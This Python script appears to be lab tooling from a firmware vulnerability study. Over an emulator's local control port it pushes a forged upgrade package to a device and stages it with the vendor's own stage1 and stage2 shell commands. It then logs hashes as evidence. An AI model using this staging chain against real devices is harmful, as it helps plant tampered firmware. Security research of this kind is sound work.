#!/usr/bin/env python3
"""push_stage.py <run_dir> <poc.tar.gz> <evidence_dir>

The lab could not complete the web login, so the forged package is handed to the device the way
the vendor's own upload code leaves it (load_package_proc_stage1 writes the upload to
/backup/apps/upgrade/package.tar.gz, stage2 extracts the named container to /backup/apps/package.ldf).
The file travels over the lab operator channel; the two shell lines below are the vendor's system()
commands copied from the binary.
"""
import hashlib, json, socket, sys, time

run, poc, ev = sys.argv[1], sys.argv[2], sys.argv[3]
info = json.load(open(run + '/vm.json'))
blob = open(poc, 'rb').read()
out = open(ev + '/stage.log', 'w')


def log(s):
    print(s.rstrip('\n'))
    out.write(s)
    out.flush()


s = socket.create_connection(('127.0.0.1', info['portctl']), timeout=5)
s.settimeout(120)
s.sendall(b'head -c %d > /tmp/upload.bin; echo "PUSH rc=$?"\n' % len(blob))
time.sleep(1)
s.sendall(blob)
buf = b''
while b'PUSH rc=' not in buf:
    buf += s.recv(65536)
log('[guest] ' + buf.decode('latin1').strip())
cmd = ('sha256sum /tmp/upload.bin /flash/etc/rc.start /flash/apps/upgrade /flash/apps/package/rc.start; '
       'echo "--- vendor staging commands (strings of firmware, load_api.c stage1/stage2) ---"; '
       'mkdir -p /backup/apps/upgrade && cp /tmp/upload.bin /backup/apps/upgrade/package.tar.gz && echo "stage1: /backup/apps/upgrade/package.tar.gz written"; '
       'gunzip -c /backup/apps/upgrade/package.tar.gz | tar -xOf - dagpkgark.ldf > /backup/apps/package.ldf && echo "stage2: dagpkgark.ldf extracted to /backup/apps/package.ldf"; '
       'sync; ls -l /backup/apps/package.ldf /backup/apps/upgrade/package.tar.gz; sha256sum /backup/apps/package.ldf /backup/apps/upgrade/package.tar.gz; '
       'echo "rc.start BEFORE: $(sha256sum < /flash/etc/rc.start | cut -c1-64)"; cat /mnt/backup/bootcount; echo "STAGE rc=$?"\n')
s.sendall(cmd.encode())
buf = b''
while b'STAGE rc=' not in buf:
    buf += s.recv(65536)
s.close()
log('[guest] ' + buf.decode('latin1').replace('\r\n', '\n').strip())
log('[host ] poc.tar.gz sha256 ' + hashlib.sha256(blob).hexdigest())
